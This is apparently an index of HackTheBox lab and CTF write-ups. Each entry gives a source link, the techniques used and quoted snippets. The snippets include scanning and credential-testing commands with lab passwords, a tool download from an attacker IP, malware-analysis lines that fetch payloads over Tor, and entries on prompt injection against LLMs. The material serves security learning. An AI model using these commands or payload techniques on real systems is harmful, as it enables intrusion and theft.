- Source : `achines/medium/README.md` — https://itssunshinexd.medium.com/htb-writeup-variatype-dc75e409ee8e
- Techniques indexées : Dump exposed `.git`, recover deleted-commit creds, fontTools varLib XML injection writes PHP webshell, FontForge ZIP filename command injection for user, sudo Python script downloads remote setuptools wheel with path traversal for root

## Cascade
- Source : `achines/medium/README.md` — https://www.hackingarticles.in/cascade-hackthebox-walkthrough/
- Techniques indexées : LDAP Base64 Encoded Creds, .NET Reversing, TempAdmin AD Object
  - `Decrypting AES encrypted hash`
  - `Since these labs are online, therefore they have static IP. The IP of Cascade is <IP> so let’s start with nmap port enumeration.`
  - `nmap -A <IP>`
  - `Next, we used ldapsearch to perform LDAP-queries and saved the output in the result.txt file.`
  - `ldapsearch -x -b "dc=cascade,dc=local" -H ldap://<IP>`
  - `The result of the above query gave us a user named Ryan Thompson and also we found base64 encoded string “clk0bjVldmE=”.`
  - `Now our next task is to decode the string which we found above in ldapsearch. And we found a password “rY4n5eva”.`
  - `echo "clk0bjVldmE=" | base64 –d`

## Cascade
- Source : `achines/medium/README.md` — https://chr0x6eos.github.io/2020/07/25/htb-Cascade.html
- Techniques indexées : LDAP Base64 Encoded Creds, .NET Reversing, TempAdmin AD Object
  - `We begin our enumeration with a nmap scan for open ports.`
  - `root@darkness:~# nmap`
  - `Nmap scan report`
  - `Windows Server 2008 R2 SP1`
  - `CPE: cpe:/o:microsoft:windows_server_2008:r2:sp1, cpe:/o:microsoft:windows`
  - `) are the most interesting ones. Nmap already gives us a bit of information about the domain by giving us the domain-name:`
  - `We can connect to the LDAP server using ldapsearch.`
  - `root@darkness:~# ldapsearch`

## Cascade
- Source : `achines/medium/README.md` — https://ivanitlearning.wordpress.com/2020/12/16/hackthebox-cascade/
- Techniques indexées : LDAP Base64 Encoded Creds, .NET Reversing, TempAdmin AD Object
  - `/usr/share/doc/python3-impacket/examples/GetNPUsers.py:413: SyntaxWarning: "is" with a literal. Did you mean "=="?`
  - `nmap LDAP enum scripts. Finding nothing I then ran`
  - `(Invoke-WebRequest) to download files to the target and Powershell FTP upload to upload files. Read`
  - `but notably no 80, 443 meaning no Web exploits. LDAP and Kerberos ports are open though. Let’s see what crackmapexec fingerprints`
  - `root@kali:~/CTF/HTB/Cascade# crackmapexec smb <IP>`
  - `root@kali:~/CTF/HTB/Cascade# crackmapexec winrm <IP>`
  - `suggests its either Windows 7 or 2008 R2. We can also add the domain to /etc/hosts.`
  - `root@kali:~/CTF/HTB/Cascade# smbclient --no-pass -L \\\\cascade.local`

## DevArea
- Source : `achines/medium/README.md` — https://tomatobuster.github.io/WriteUps/writeups/devarea.html
- Techniques indexées : XOP Include SSRF in CXF SOAP service reads files as dev_ryan, leak HoverFly creds, CVE-2024-45388 path traversal for RCE, syswatch bash overwrite for root
  - `Two CVEs chained together — XOP Include SSRF for file read, middleware injection for RCE. First flag done. Time to go deeper.`
  - `03 — XOP Include SSRF via CVE-2022-46364 (Apache CXF)`
  - `05 — RCE via CVE-2024-45388 (HoverFly Middleware)`
  - `Starting Nmap 7.95 ( https://nmap.org ) at 2026-03-31 15:29 CEST`
  - `python3 CVE-2022-46364.py \`
  - `We kick things off with a standard nmap service scan. The target exposes`
  - `nmap -sV -sC devarea.htb`
  - `Nmap scan report for devarea.htb (<IP>)`

## DevArea
- Source : `achines/medium/README.md` — https://www.ibrahimisiaqbolaji.com/2026/03/devarea-htb-write-up.html
- Techniques indexées : XOP Include SSRF in CXF SOAP service reads files as dev_ryan, leak HoverFly creds, CVE-2024-45388 path traversal for RCE, syswatch bash overwrite for root

## HackTheBox - Jupiter - YouTube
- Source : `achines/medium/README.md` — https://www.youtube.com/watch?v=HOvVjVw3pww
- Techniques indexées : Grafana SQLi (PostgreSQL), Jupyter Notebook RCE, Shadow Simulation
  - `### [Using gobuster to enum](https://www.youtube.com/watch?v=HOvVjVw3pww&t=220s)`
  - `### [Using gobuster to enum](https://www.youtube.com/watch?v=HOvVjVw3pww&t=220s&pp=0gcJCTQDDuyUWbzu)`
  - `### [Got a SSH Shell as the PostgreSQL user, then finding port 8888 and enumerating that port](https://www.youtube.com/watch?v=HOvVjVw3pww&t=908s)`
  - `### [Jovian can run sattrack as as root (via sudo), running strace to discover that it reads the config from /tmp](https://www.youtube.com/watch?v=HOvVjVw3pww&t=1725s)`
  - `### [Editing the sattrick config to download an authorized_keys file to root's .ssh directory](https://www.youtube.com/watch?v=HOvVjVw3pww&t=1890s)`
  - `### [Pretending /root/.ssh didn't exist, getting a shell through cron](https://www.youtube.com/watch?v=HOvVjVw3pww&t=1995s)`

## HackTheBox - Monteverde - YouTube
- Source : `achines/medium/README.md` — https://www.youtube.com/watch?v=HTJjPZvOtJ4
- Techniques indexées : Azure AD Enum, Password Spraying, Azure AD Connect
  - `### [Building a password list with hashcat --stdout (Forest Video does it better)](https://www.youtube.com/watch?v=HTJjPZvOtJ4&t=386s)`
  - `### [CrackMapExec shows SABatchJobs:SABatchJobs are valid credentials](https://www.youtube.com/watch?v=HTJjPZvOtJ4&t=521s)`

## HackTheBox - Sandworm - YouTube
- Source : `achines/medium/README.md` — https://www.youtube.com/watch?v=RD58QpRu7u4
- Techniques indexées : PGP Signature Verification SSTI, Rust Sandbox Escape, Firejail CVE
  - `### [Testing a SSTI Payload in the username of the key, and seeing it will dump the config](https://www.youtube.com/watch?v=RD58QpRu7u4&t=760s)`
  - `### [Finding a SSTI Payload with Jinja2 that gives code execution... First attempt fails](https://www.youtube.com/watch?v=RD58QpRu7u4&t=925s)`
  - `hi, how you knew it was jinja2 to do the SSTI payload ?`
  - `### [Testing a different SSTI Payload and getting code execution](https://www.youtube.com/watch?v=RD58QpRu7u4&t=1163s)`
  - `### [Start of nmap](https://www.youtube.com/watch?v=RD58QpRu7u4&t=60s)`
  - `### [Finding their public key, then sending an encrypted message that contains a XSS Test payload](https://www.youtube.com/watch?v=RD58QpRu7u4&t=190s)`
  - `### [Finding their public key, then sending an encrypted message that contains a XSS Test payload](https://www.youtube.com/watch?v=RD58QpRu7u4&t=190s&pp=0gcJCTQDDuyUWbzu)`
  - `### [Reverse shell returned, discovering we are in a jail, attempting to get chisel up and running and failing](https://www.youtube.com/watch?v=RD58QpRu7u4&t=1300s)`

## Helix
- Source : `achines/medium/README.md` — https://www.ibrahimisiaqbolaji.com/2026/05/helix-htb-write-up.html
- Techniques indexées : Enumerate vhost `flow.helix.htb:8080/nifi`, abuse ExecuteSQL processor with malicious H2 JDBC URL, exploit H2 CREATE ALIAS Java aliases for RCE, sudo abuse for root

## Helix
- Source : `achines/medium/README.md` — https://1337sheets.com/hack-the-box-htb-helix-writeup-medium-weekly-may-8th-2026/
- Techniques indexées : Enumerate vhost `flow.helix.htb:8080/nifi`, abuse ExecuteSQL processor with malicious H2 JDBC URL, exploit H2 CREATE ALIAS Java aliases for RCE, sudo abuse for root
  - `2.1 Nmap Port Scanning`
  - `nmap -p- -sV -sC -T4 [TARGET_IP]`
  - `During virtual host enumeration using ffuf, I identified`

## HTB Season 10: Interpreter Writeup
- Source : `achines/medium/README.md` — https://www.jimmexploit.blog/blog/htb-season-10-interpreter-writeup
- Techniques indexées : Pre-auth Java XStream deserialization in Mirth Connect REST API for shell, dump SQLite hash for SSH, exploit Python eval() in root-bound localhost service for root
  - `Starting Nmap 7.95 ( https://nmap.org ) at 2026-04-01 15:21 EET`
  - `start with nmap`
  - `jimmex@attacker ➜ nmap -sC -sV -vv -oA initial <IP>`
  - `Nmap scan report for <IP>`
  - `22/tcp open ssh syn-ack ttl 63 OpenSSH 9.2p1 Debian 2+deb12u7 (protocol 2.0)`

## Interpreter
- Source : `achines/medium/README.md` — https://1337sheets.com/hack-the-box-season-ten-htb-interpreter-writeup-medium-weekly-february-twenty-first/
- Techniques indexées : Pre-auth Java XStream deserialization in Mirth Connect REST API for shell, dump SQLite hash for SSH, exploit Python eval() in root-bound localhost service for root
  - `Server-Side Template Injection (SSTI)`
  - `Initial Foothold - CVE-2023-43208 (Mirth Connect Pre-Auth RCE)`
  - `nmap -sC -sV -p- --min-rate 5000 10.129.x.x`
  - `22/tcp open ssh OpenSSH 9.2p1 Debian 2+deb12u7`
  - `curl -sk -H "X-Requested-With: XMLHttpRequest" https://10.129.x.x/api/server/version`
  - `, a pre-authenticated Remote Code Execution (RCE) vulnerability.`
  - `endpoint that accepts XML input and processes it through a Mirth Connect channel. This channel uses Python-based string formatting, which is vulnerable to`

## Jupiter
- Source : `achines/medium/README.md` — https://erichogue.ca/2023/10/HTB/Jupiter
- Techniques indexées : Grafana SQLi (PostgreSQL), Jupyter Notebook RCE, Shadow Simulation
  - `In Jupiter I had to exploit an SQL Injection and run code through a network simulator, a Jupyter Notebook, and a satellite tracking application to get to root.`
  - `/usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz`
  - `wget <IP>/chisel`
  - `I contained commands to run as different simulated hosts. I wrote my SSH public key in a file and modified the configuration to copy it in juno’s .ssh folder.`
  - `I created an SSH tunnel, reloaded the UI, and used the found token to connect.`
  - `"nmap -vvv -p "`
  - `~] Starting Nmap 7.94`
  - `Nmap scan report`

## Jupiter
- Source : `achines/medium/README.md` — https://threatninja.net/hack-the-box-jupiter-machine-walkthrough-medium-difficulty/
- Techniques indexées : Grafana SQLi (PostgreSQL), Jupyter Notebook RCE, Shadow Simulation
  - `nmap -sC -sV -p- <IP Address> -PN`
  - `Starting Nmap`
  - `nmap.org ) at`
  - `Nmap scan report`
  - `tcp open ssh OpenSSH`
  - `Therefore, let’s enumerate the directory by using the gobuster tool. Sadly, we didn’t find any useful directories that we can investigate further`
  - `As a result, let’s obtain an SSH connection to the machine by inserting our public key into the machine.`
  - `Finally, we have successfully accessed the machine via SSH service.`

## Just a moment...
- Source : `achines/medium/README.md` — https://thecybersecguru.com/ctf-walkthroughs/beginners-guide-to-conquering-devarea-on-hackthebox/
- Techniques indexées : XOP Include SSRF in CXF SOAP service reads files as dev_ryan, leak HoverFly creds, CVE-2024-45388 path traversal for RCE, syswatch bash overwrite for root

## Logging
- Source : `achines/medium/README.md` — https://1337sheets.com/hack-the-box-season-10-htb-logging-writeup-medium-weekly-april-18th-2026/
- Techniques indexées : LFI to read Apache logs, poison User-Agent header with PHP payload, trigger via include for shell, abuse misconfigured cron script for root
  - `: recovered NT hash for`
  - `netexec smb <TARGET_IP> -u wallace.everette -p 'Welcome2026@'`
  - `netexec ldap <TARGET_IP> -u wallace.everette -p 'Welcome2026@'`
  - `netexec winrm <TARGET_IP> -u wallace.everette -p 'Welcome2026@'`
  - `netexec smb <TARGET_IP> -u wallace.everette -p 'Welcome2026@' --shares`
  - `netexec smb <TARGET_IP> -u wallace.everette -p 'Welcome2026@' --share Logs --dir .`

## Logging
- Source : `achines/medium/README.md` — https://www.ibrahimisiaqbolaji.com/2026/04/logging-htb-write-up.html
- Techniques indexées : LFI to read Apache logs, poison User-Agent header with PHP payload, trigger via include for shell, abuse misconfigured cron script for root

## Logging
- Source : `achines/medium/README.md` — https://4xura.com/writeups-for-ctfs/htb/htb-writeup-logging/
- Techniques indexées : LFI to read Apache logs, poison User-Agent header with PHP payload, trigger via include for shell, abuse misconfigured cron script for root

## Page not found | HavocSec
- Source : `achines/medium/README.md` — https://havocsec.me/pentesting/hackthebox/htb-variatype-complete-writeup
- Techniques indexées : Dump exposed `.git`, recover deleted-commit creds, fontTools varLib XML injection writes PHP webshell, FontForge ZIP filename command injection for user, sudo Python script downloads remote setuptools wheel with path traversal for root

## PingPong
- Source : `achines/medium/README.md` — https://www.ibrahimisiaqbolaji.com/2026/04/pingpong-htb-write-up.html
- Techniques indexées : Enumerate `ping.htb` + `pong.htb` cross-forest trust (NTLM disabled, Kerberos-only, AES256), MSSQL/Kerberos delegation to compromise dc2.pong.htb, extract cross-realm material, abuse AD CS template for Administrator@ping.htb cert

## PingPong
- Source : `achines/medium/README.md` — https://4xura.com/writeups-for-ctfs/htb/htb-writeup-pingpong/
- Techniques indexées : Enumerate `ping.htb` + `pong.htb` cross-forest trust (NTLM disabled, Kerberos-only, AES256), MSSQL/Kerberos delegation to compromise dc2.pong.htb, extract cross-realm material, abuse AD CS template for Administrator@ping.htb cert

## PingPong
- Source : `achines/medium/README.md` — https://blog.toshith.in/story/NjY
- Techniques indexées : Enumerate `ping.htb` + `pong.htb` cross-forest trust (NTLM disabled, Kerberos-only, AES256), MSSQL/Kerberos delegation to compromise dc2.pong.htb, extract cross-realm material, abuse AD CS template for Administrator@ping.htb cert

## PingPong
- Source : `achines/medium/README.md` — https://hackindex.io/writeups/pingpong
- Techniques indexées : Enumerate `ping.htb` + `pong.htb` cross-forest trust (NTLM disabled, Kerberos-only, AES256), MSSQL/Kerberos delegation to compromise dc2.pong.htb, extract cross-realm material, abuse AD CS template for Administrator@ping.htb cert
  - `Starting Nmap 7.99 ( https://nmap.org ) at 2026-05-01 19:07 +0200`
  - `Starting Nmap 7.99 ( https://nmap.org ) at 2026-05-01 19:09 +0200`
  - `Nmap scan report for <IP>`
  - `Nmap done: 1 IP address (1 host up) scanned in 87.09 seconds`
  - `Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .`
  - `Nmap done: 1 IP address (1 host up) scanned in 28889.16 seconds`
  - `sudo timedatectl`
  - `sudo ntpdate`

## PingPong
- Source : `achines/medium/README.md` — https://vapt.services/pingpong-htb-machine-a-realistic-red-team-simulation-in-disguise/
- Techniques indexées : Enumerate `ping.htb` + `pong.htb` cross-forest trust (NTLM disabled, Kerberos-only, AES256), MSSQL/Kerberos delegation to compromise dc2.pong.htb, extract cross-realm material, abuse AD CS template for Administrator@ping.htb cert

## Resolute
- Source : `achines/medium/README.md` — https://zweilosec.github.io/posts/resolute/
- Techniques indexées : Anonymous LDAP, Password Spraying, DnsAdmins DLL Injection

## Resolute
- Source : `achines/medium/README.md` — https://www.hackingarticles.in/resolute-hackthebox-walkthrough/
- Techniques indexées : Anonymous LDAP, Password Spraying, DnsAdmins DLL Injection
  - `So, in order to exploit that capability of ryan user as a DnsAdmins, we crafted a dll payload using Metasploit as shown in the image.`
  - `Crafting a DLL payload`
  - `Transferring the DLL payload`
  - `Executing the Payload`
  - `Now that we have the IP Address. We need to enumerate open ports on the machine. For this, we will be running a nmap scan.`
  - `nmap -sC -sV <IP>`
  - `Then using the smbserver.py a script part of impacket toolkit we sent it to that target machine.`
  - `python3 smbserver.py -smb2support raj /root/`

## Resolute
- Source : `achines/medium/README.md` — https://chr0x6eos.github.io/2020/05/30/htb-Resolute.html
- Techniques indexées : Anonymous LDAP, Password Spraying, DnsAdmins DLL Injection
  - `Starting of with a nmap to check for open ports.`
  - `root@silence:~# nmap`
  - `Nmap scan report`
  - `1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :`
  - `We have quite a few ports open. Nmap already gives us the domain name (megabank.local), so let us enumerate the domain a bit more using NetBIOS.`
  - `Privesc to ryan`
  - `Seems like ryan is the only other user on the system. Let us search for information on how to privesc to ryan.`
  - `Privesc to root`

## Sandworm
- Source : `achines/medium/README.md` — https://threatninja.net/hack-the-box-sandworm-machine-walkthrough-medium/
- Techniques indexées : PGP Signature Verification SSTI, Rust Sandbox Escape, Firejail CVE
  - `Let’s execute the exploit with the Python3 command`
  - `nmap -sC -sV -p- <IP Address> -PN`
  - `Starting Nmap`
  - `nmap.org ) at`
  - `Nmap scan report`
  - `tcp open ssh OpenSSH`
  - `Boom! We have SSTI vector attack work as shown above.`
  - `on the gpg key so that we can ensure the injection work`

## Sandworm
- Source : `achines/medium/README.md` — https://erichogue.ca/2023/11/HTB/Sandworm
- Techniques indexées : PGP Signature Verification SSTI, Rust Sandbox Escape, Firejail CVE
  - `/usr/lib/python3/dist-packages/wfuzz/__init__.py:34: UserWarning:Pycurl is not compiled against Openssl. Wfuzz might not work correctly when fuzzing SSL sites. Check Wfuzz`
  - `The first thing I tried was the contact form. I created a simple payload with XXS and SSTI in it.`
  - `I tested it by generating a key where the name would be a simple SSTI and XSS payload. The XSS was rejected because the name cannot contain`
  - `lrwxrwxrwx 1 nobody nogroup 19 Sep 4 11:42 python3 -> /usr/bin/python3.10`
  - `I thought I might be in a Docker container. But the hostname (sandworm) did not look like a Docker hostname. And there was no`
  - `I tried both passwords with SSH, but they did not work. The MySQL client was not available, and I could not download Chisel on the machine to open a tunnel.`
  - `in the name field of a key. Next I had to find a user’s credentials, abuse a cron to get back to the first user I found. And finally exploit a vulnerability in`
  - `"nmap -vvv -p "`

## (HTB) Snake Challenge Walk-through for NOOBS
- Source : `hallenges/README.md` — https://medium.com/@Tarun.N/htb-snake-challenge-walk-through-for-noobs-2475ea7a38ab
  - `We see that the file extension is _.py_ which tells us that it’s written in Python. Now hit the terminal and execute it as follows.`

## 0ld is g0ld
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/0ld-is-g0ld/
  - `to extract a hash and pass it to`
  - `Loaded 1 password hash (PDF [MD5 SHA2 RC4/AES 32/64])`

## 0xBOverchunked
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/0xboverchunked/
- Techniques indexées : HTTP Chunked Encoding, SQLi WAF Bypass
  - `"<div class='results'>SQL Injection attempt identi`
  - `uses prepared statements, so there is no SQL injection (actually, the WAF is useless). On the other hand,`
  - `is vulnerable to SQL injection.`
  - `I decided to use Go to implement the Boolean-based SQLi exploit, because we can use threads and go faster.`

## 400curves
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/400curves/
  - `We are provided with the server source code in Python:`
  - `. Then, send it to the server and solve the ECDLP. These tasks are implemented in the following Python code (importing SageMath functions):`
  - `#!/usr/bin/env python3`

## 404: ページが見つかりませんでした | Hack Lab. 256
- Source : `hallenges/README.md` — https://hack-lab-256.com/en/ai-llm-prompt-injection/1680/
- Techniques indexées : AI Travel Screening Bypass, Prompt Injection
  - `URL Source: https://hack-lab-256.com/en/ai-llm-prompt-injection/1680/`

## 410 account suspended — Medium
- Source : `hallenges/README.md` — https://medium.com/@0xk3r0/hackthebox-apkey-mobile-challenge-6e3cf5647c2d
- Techniques indexées : APK Analysis, Smali Code, JADX

## 410 account suspended — Medium
- Source : `hallenges/README.md` — https://medium.com/@xprotagonist_/manager-hackthebox-intro-to-android-exploitation-track-by-xprotagonist-7e1ac22fd79a

## 410 account suspended — Medium
- Source : `hallenges/README.md` — https://medium.com/@sturu/hackthebox-exatlon-reversing-challenge-writeup-a98243ed5c36

## 410 account suspended — Medium
- Source : `hallenges/README.md` — https://medium.com/@paragbhosale9440/htb-prometheon-exploiting-alignment-boundaries-in-ai-via-prompt-injection-5a195e16a256
- Techniques indexées : Multi-Stage Prompt Injection, LLM Bypass
  - `URL Source: https://medium.com/@paragbhosale9440/htb-prometheon-exploiting-alignment-boundaries-in-ai-via-prompt-injection-5a195e16a256`

## 410 Deleted by author — Medium
- Source : `hallenges/README.md` — https://0x-professor.medium.com/magic-vault-hackthebox-blockchain-challenge-writeup-078f6c1ed87d
- Techniques indexées : Private Storage Read, Block Mechanics

## 410 post suspended — Medium
- Source : `hallenges/README.md` — https://infosecwriteups.com/hackthebox-survival-of-the-fittest-blockchain-challenge-writeup-e7302c787d20
- Techniques indexées : Smart Contract Interaction, cast

## [7rocky.github.io](https://7rocky.github.io/en/ctf/htb-challenges/)
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/

## [Blog](https://0xrick.github.io/categories/)
- Source : `hallenges/README.md` — https://0xrick.github.io/categories/

## [Easy]OSINT Challenges Writeup: Hack The Box
- Source : `hallenges/README.md` — https://vinayakagrawal95.medium.com/easy-osint-challenges-hack-the-box-3bb3da3f186d

## [EN] HackTheBox RetoRetro — Reversing Challenge Writeup
- Source : `hallenges/README.md` — https://medium.com/@f0xtty/en-hackthebox-retoretro-reversing-challenge-writeup-9db06d6ace2e
  - `wget https://github.com/openssl/openssl/releases/download/OpenSSL_1_1_1s/openssl-1.1.1s.tar.gz`
  - `./config - prefix=/opt/openssl - openssldir=/opt/openssl/ssl`
  - `export LD_LIBRARY_PATH=/opt/openssl/openssl-1.1.1s`
  - `When searching for strings in the binary, we see several interesting strings, but for now we are interested in seeing the flow of the text that appeared previously.`
  - `mkdir openssl`
  - `gunzip openssl-1.1.1s.tar.gz`
  - `tar xvf openssl-1.1.1s.tar`
  - `cd openssl-1.1.1s/`

## [GitBook](https://zweilosec.gitbook.io/htb-writeups)
- Source : `hallenges/README.md` — https://zweilosec.gitbook.io/htb-writeups

## [GitHub](https://github.com/Esther7171/HackTheBox-Writeups-Walkthroughs)
- Source : `hallenges/README.md` — https://github.com/Esther7171/HackTheBox-Writeups-Walkthroughs
  - `Nmap, Python scripting, DNS enumeration, OSINT, footprinting, corporate recon`
  - `Web proxies, Ffuf, SQLi, XSS, File Inclusion, Command Injection, Web apps security`
  - `Buffer overflows, intro to assembly`
  - `CVE-2023-30253`
  - `Web app exploitation, LFI, SQLi`

## [GitHub](https://github.com/Hackplayers/hackthebox-writeups)
- Source : `hallenges/README.md` — https://github.com/Hackplayers/hackthebox-writeups
- Techniques indexées : Web, Crypto, Forensics, Mobile, Stego, OSINT

## [GitHub](https://github.com/rishitsaiya/HackTheBox-Challenges)
- Source : `hallenges/README.md` — https://github.com/rishitsaiya/HackTheBox-Challenges
- Techniques indexées : Crypto, Web, OSINT, Forensics, Reversing

## [Medium]OSINT Challenges Writeup: Hack The Box
- Source : `hallenges/README.md` — https://vinayakagrawal95.medium.com/medium-osint-challenges-writeup-hack-the-box-a170fa2b4fa
  - `**SSH default password ? SupSecStart#Winter2018!`
  - `**It’s base64. Decode it.**`

## [pwn] Hack The Box — Ropme Write-up
- Source : `hallenges/README.md` — https://medium.com/@gabriel.pirjolescu/pwn-hack-the-box-ropme-write-up-b40179cf5573
  - `To know how to exploit the buffer overflow vulnerability, we also need to look at the protections that are in place for this executable.`
  - `**Buffer overflow protections**`
  - `* [https://www.gnu.org/software/gdb/](https://www.gnu.org/software/gdb/)`
  - `Title: [pwn] Hack The Box — Ropme Write-up`
  - `URL Source: https://medium.com/@gabriel.pirjolescu/pwn-hack-the-box-ropme-write-up-b40179cf5573`
  - `The remote exploit`

## A Nightmare On Math Street
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/pwn/nightmare/
  - `Progress from binary exploitation fundamentals to advanced exploit development in Linux across user space, heap, ARM, kernel, and browser targets.`
  - `format stores the number of characters printed up to the format into the address referenced by the format. For instance, if we put an address in our first 8 bytes of payload, using`
  - `Now, I will use a simple Python script to test the first 50 positions in the stack:`
  - `#!/usr/bin/env python3`
  - `Let’s use GDB to find what are some addresses for:`
  - `Let’s run the exploit in remote as is:`
  - `In order to craft the payload,`
  - `fermat-strings`

## AbraCryptabra
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/abracryptabra/
  - `We are provided with the server source code in Python:`

## AbuseHumanDB
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/abusehumandb/
- Techniques indexées : XSS Chain, Bot Exploitation
  - `Exploit strategy`
  - `Exploit development`
  - `and a simple HTTP web server using Python:`

## AESWCM
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/aeswcm/
  - `Implementation in Python`
  - `We got the Python source code of the server:`

## AHS512
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/ahs512/
  - `Analyzing the hash function`
  - `We got the Python source code of the server:`
  - `**************** Welcome to the Hash Game. *******`
  - `* Hash functions are really spooky.`
  - `Find a message that generate the same hash as this`
  - `) and we are asked to find a collision with a given hash:`
  - `**************** Welcome to the Hash Game. ****************`
  - `* Hash functions are really spooky. *`

## AI Space
- Source : `hallenges/README.md` — https://www.1337sheets.com/p/hack-the-box-challenge-ai-space-ml-writeup
- Techniques indexées : Multidimensional Scaling, Data Analysis
  - `suffix pointed straight to a NumPy array, a common data format in Python. My first order of business was to peek inside.`
  - `I always like to start with a fresh Python virtual environment for CTF tooling:`
  - `python -m venv venv`

## Alien Cradle
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/alien-cradle/
  - `signs on strings:`
  - `Now it is fully deobfuscated, it will download some encoded/compressed payload and execute it.`

## Alien Saboteaur
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/alien-saboteaur/
  - `Python implementation`
  - `To solve this issue, we can run Ubuntu 22.04 in a Docker container and take the library and loader and patch the binary:`
  - `work, we can use GDB:`
  - `Here we have another loop. It takes a character from a buffer (at the address stored in`
  - `>>> from pwn import p64, p8, xor`
  - `or not. So, let’s bypass this:`
  - `instructions. Let’s do it in Python:`
  - `>>> from pwn import xor`

## alphascii clashing
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/alphascii-clashing/
  - `So, the objective is to find two different alphanumeric strings whose MD5 hash collide. A quick search on the Internet shows a`
  - `We are given the Python source code of the server:`
  - `In order to get the flag, we will need to find a username whose MD5 hash collides with a different username that already exists on the database. In other words, we need`
  - `The requirement here is that the username and the password are alphanumeric strings, as expected for this kind of fields.`

## Amidst Us
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/amidst-us/
  - `If we analyze the given source code, we have a Flask application (in Python). This is`
  - `CVE-2022-22817`
  - `and run arbitrary Python code.`
  - `The injection is in the`
  - `parameter, which should be an RGB value, but it is not validated. Hence, we can try the injection importing the`
  - `curl <IP>:32326/api/alphafy -d`
  - `curl: (52) Empty reply from server`
  - `Since the response lasts more than 5 seconds, we have Remote Code Execution (RCE). Now, we can move the`

## Ancient Encodings
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/ancient-encodings/
- Techniques indexées : Base Encoding, Hex Encoding
  - `We are given the Python source code to encrypt the flag:`
  - `As can be seen, the flag is converted to Base64 encoding, then to a decimal number and finally to hexadecimal format.`
  - `So, we only need to transform the hexadecimal string to a bytes and then Base64-decode the result.`

## Android-in-the-middle
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/android-in-the-middle/
  - `We have the Python source code to launch a local instance for the challenge:`

## Anti Flag
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/anti-flag/

## APKrypt
- Source : `hallenges/README.md` — https://csbygb.gitbook.io/pentips/writeups/htbtracks/htb-intro-to-android-exploitation-track
- Techniques indexées : APK Decompilation, Key Recovery
  - `sudo python3 -m venv frida`
  - `We know we could modify the smali code. Maybe we could change the hash to a custom hash like my name in md5 or test or anything.`
  - `For this challenge we need to bypass certificate pinning.`
  - `adb shell "chmod 755 /data/local/tmp/frida-server"`
  - `wget https://raw.githubusercontent.com/httptoolkit/frida-android-unpinning/main/frida-script.js`
  - `Now we should be able to intercept the traffic and actually see it in Burp (frida server should still be running for this process)`
  - `And we got the flag from Burp`
  - `We need to exactly the same process as we did for Pinned and bypass cert pining.`

## Arranged
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/crypto/arranged/

## Art
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/misc/art/

## Artifact Of Dangerous Sighting
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/artifact-of-dangerous-sighting/
  - `This is a PowerShell payload that is encoded in Base64 (passed to PowerShell with`
  - `.exe" -ep bypass - < C:\Windows\Tasks\ActiveSyncProvider.dll:hidden.ps1</Data>`
  - `(Execution Policy Bypass). At this point, I knew that there was something hidden in`
  - `to decode the payload:`
  - `cmd /c curl -s -x socks5h://localhost:9050 $link_7zdll -o $7zdll;`
  - `cmd /c curl -s -x socks5h://localhost:9050 $link_7zexe -o $7zexe;`

## Automation
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/forensics/automation/
  - `. The response contains Base64-encoded data:`
  - `Property Strings;`
  - `$out[$num].Strings[`
  - `Since we have the AES key from the script, we can decrypt all the payloads using Python:`
  - `>>> from base64 import b64decode as b64d`

## baby auth
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-auth/
  - `The session cookie looks encoded in Base64, so let’s try to decode it (beware of URL encoding):`
  - `It shows our username, so maybe we can modify the cookie and get access as`
  - `If the server is vulnerable, when we refresh the page, the cookie will tell the server that we are`

## baby BoneChewerCon
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-bonechewercon/
- Techniques indexées : SSTI, Sandbox Escape

## baby breaking grad
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-breaking-grad/
  - `However, we can find some articles showing how to bypass a restrictive sandbox and get Remote Code Execution (RCE) in`
  - `Finding a working exploit`
  - `In fact, the pull request adds a new test case that looks like an exploit:`
  - `Let’s use Burp Suite (Repeater) to test a bit:`
  - `Now, let’s try the exploit:`
  - `It seems to work, since there are no errors shown. Hence, we might be able to get RCE since we can execute arbitrary JavaScript code. For instance, let’s use`
  - `Alright, so we have blind RCE. We know this because we won’t see the output of our commands:`
  - `chmod 600 /entrypoint.sh`

## baby CachedView
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-cachedview/
  - `We can easily create this server with Python (running`
  - `python -m http.server`
  - `(internal) makes it possible to bypass the two checks.`

## Baby Crypt
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/reversing/baby-crypt/

## baby interdimensional internet
- Source : `hallenges/README.md` — https://7rocky.github.io/en/ctf/htb-challenges/web/baby-interdimensional-internet/
